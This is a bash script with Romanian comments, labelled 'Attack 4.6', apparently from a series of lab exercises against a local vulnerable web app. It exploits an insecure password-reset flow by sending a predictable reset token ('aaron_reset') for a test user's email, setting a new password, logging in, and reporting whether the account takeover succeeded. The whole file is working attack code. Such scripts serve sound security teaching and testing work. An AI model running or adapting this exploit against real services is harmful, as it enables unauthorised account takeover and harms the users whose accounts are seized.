#!/bin/bash

# Atac 4.6 - Insecure Password Reset
# Folosim un token predictibil pentru a schimba parola victimei.
# Pentru ca atacul sa mearga, tokenul trebuie sa existe deja in DB.
# Putem crea tokenul din terminal folosinf comanda:
# curl -s -X POST "http://127.0.0.1:5000/api/forgot-password" \
#   -H "Content-Type: application/json" \
#   -d '{"email":"aaron@test.com"}'
# sau:
# curl -s -X POST "http://127.0.0.1:5000/api/forgot-password" -H "Content-Type: application/json" -d '{"email":"aaron@test.com"}'

BASE_URL="http://127.0.0.1:5000"

VICTIM_EMAIL="aaron@test.com"
PREDICTED_TOKEN="aaron_reset"
NEW_PASSWORD="password"

echo "[*] Attack 4.6 - Insecure Password Reset"

RESET_RESPONSE=$(curl -s -i -X POST "$BASE_URL/api/reset-password" \
    -H "Content-Type: application/json" \
    -d "{\"token\":\"$PREDICTED_TOKEN\", \"new_password\":\"$NEW_PASSWORD\"}")

echo "$RESET_RESPONSE"
echo

LOGIN_RESPONSE=$(curl -s -i -X POST "$BASE_URL/api/login" \
    -H "Content-Type: application/json" \
    -d "{\"email\":\"$VICTIM_EMAIL\", \"password\":\"$NEW_PASSWORD\"}")

echo "$LOGIN_RESPONSE"

if echo "$LOGIN_RESPONSE" | grep -q "HTTP/1.1 200 OK"; then
    echo "[+] Vulnerability confirmed: password reset takeover worked."
else
    echo "[-] Login with new password failed."
fi
